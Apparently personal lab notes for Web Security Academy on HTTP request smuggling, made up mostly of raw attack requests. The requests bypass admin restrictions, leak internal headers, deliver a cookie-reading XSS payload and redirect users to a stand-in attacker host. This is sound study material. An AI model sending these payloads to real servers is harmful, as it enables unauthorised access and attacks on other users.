[Home](../README.md) / [All topics](README.md) / HTTP and caching

# HTTP request smuggling

> **In plain words:** Two servers disagree about where one request ends and the next begins.

**On this page:** [What it is](#what-it-is) · [Before you start](#before-you-start) · [Find the flaw](#find-the-flaw) · [Use the flaw](#use-the-flaw)

## What it is

Many sites have a front-end server that passes requests to a back-end server. If they measure the length of a request differently, part of one request can become the start of the next.

| Type | Front end uses | Back end uses |
|---|---|---|
| CL.TE | `Content-Length` | `Transfer-Encoding` |
| TE.CL | `Transfer-Encoding` | `Content-Length` |
| TE.TE | `Transfer-Encoding` | Also `Transfer-Encoding`, but one server can be made to ignore it with a disguised header |

> Smuggling can affect other users. Do not test it on a live site without clear permission.

## Before you start

- In Repeater, switch from HTTP/2 to HTTP/1.
- Turn off **Update Content-Length** for TE.CL tests.
- End chunked requests with `0` and two line breaks (`\r\n\r\n`).
- Send the request twice. The effect appears in the second reply.

## Find the flaw

### 1. Basic CL.TE

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

The second reply says `Unrecognized method GPOST`.

### 2. Basic TE.CL

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

### 3. Disguised TE header

Use the same body as in the TE.CL example, with a second header that one server does not understand:

```http
Transfer-Encoding: chunked
Transfer-encoding: cow
```

### 4. Confirm CL.TE

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

The next request receives a "not found" error, because the back end answered the hidden request.

### 5. Confirm TE.CL

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

## Use the flaw

### 6. Bypass front-end rules (CL.TE)

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 139
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

### 7. Bypass front-end rules (TE.CL)

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

The first line of the body is the length of the hidden part in hexadecimal. Recalculate it if you change anything.

### 8. Reveal headers added by the front end

1. Smuggle a request to a feature that displays your input, such as search:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

2. The next request appears in the search result, including a secret header such as `X-abcdef-Ip`.
3. Use that header to act as a local user:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-abcdef-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

A login form that displays the email address can be used in the same way.

### 9. Capture other users' requests

*Needs more study.*

### 10. Deliver reflected XSS

The page displays the `User-Agent` header, so the victim does not need to click a link:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 164
Transfer-Encoding: chunked

0

GET /post?postId=10 HTTP/1.1
User-Agent: "/><script>alert(document.cookie)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

### 11. Turn an on-site redirect into an open redirect

1. The site redirects `/home` to `/home/` and builds the address from the Host header.
2. Smuggle a request with the attacker's host:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 59
Transfer-Encoding: chunked

0

GET /home HTTP/1.1
Host: attacker-website.com
Foo: X
```

3. The next user asks for a script and is redirected:

```http
HTTP/1.1 301 Moved Permanently
Location: https://attacker-website.com/home/
```

### 12. Web cache poisoning

*My notes have only the heading for this part.*

---

Previous: [Host header injection](35-host-header.md) | Next: [Web cache poisoning](37-web-cache-poisoning.md)
